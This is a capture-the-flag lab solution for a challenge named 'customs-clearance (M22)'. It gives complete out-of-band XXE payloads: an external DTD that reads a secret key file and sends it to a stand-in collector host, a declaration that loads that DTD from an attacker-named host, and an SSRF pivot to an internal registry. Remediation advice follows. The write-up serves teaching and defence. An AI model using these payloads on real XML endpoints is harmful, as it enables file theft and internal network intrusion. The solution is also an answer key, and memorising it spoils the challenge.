# Solution — customs-clearance (M22)

**Chain:** out-of-band XML External Entity injection (OOB XXE, CWE-611) → local file disclosure → SSRF pivot into an internal Core service.

## Why out-of-band

`POST /declare` resolves `DOCTYPE` and external entities but never reflects the parsed document, so classic in-band XXE (`&xxe;` printed back) yields nothing. The data must leave through a side channel: an external DTD defines a parameter entity whose `SYSTEM` URL embeds the stolen content, and the parser's fetch of that URL carries the data out. The range has no outbound internet, so the lab provides an in-range stand-in for the attacker's server (`PUT /oob/dtd`) and collector (`GET /oob/log`).

## Stage 1 — exfiltrate the customs key (k1)

Publish the external DTD:
```
PUT /oob/dtd
<!ENTITY % file SYSTEM "file:///srv/customs/secret.key">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://collector.oob.internal/log?data=%file;'>">
%eval;
%exfil;
```
`&#x25;` is a character reference for `%`; it delays the `%exfil` declaration until `%eval;` expands, so `%file;` is read and spliced into the collector URL at that moment. Then submit a declaration that pulls the DTD in:
```
POST /declare   (Content-Type: application/xml)
<?xml version="1.0"?>
<!DOCTYPE declaration [
  <!ENTITY % remote SYSTEM "http://attacker.oob.internal/evil.dtd">
  %remote;
]>
<declaration><ref>BL-9931</ref></declaration>
```
The parser fetches the DTD, reads `file:///srv/customs/secret.key`, and requests `http://collector.oob.internal/log?data=<key>`. Read the key at `GET /oob/log` — that is the flag.

## Stage 2 — pivot to the Core registry (k2)

Keep the same structure, point `%file` at the internal host:
```
<!ENTITY % file SYSTEM "http://core-registry.internal/node">
```
Re-submit the same declaration. The parser fetches `http://core-registry.internal/node` — an internal-only Core document registry no public client should reach. That SSRF emits `impact.proven`; the registry response confirms the declaration pointed at a Core node all along.

## Why the fix is the lesson

- **Disable DOCTYPE / external entities** in the XML parser (no DTD processing, no external general or parameter entities, no external DTD loading). That single setting kills every stage.
- Never resolve `SYSTEM` URLs to the filesystem or internal network; if a parser must fetch, apply an SSRF allow-list and block link-local/internal hosts.
- Treat a blind endpoint as no safer than a verbose one — out-of-band channels extract data the response never shows.

## Story note

The customs parser reads a sealed key and then, on the same malformed papers, opens a line to Core's own document registry. The shipping declarations were addressed to a Core node the whole time — the port and Core run on one system.
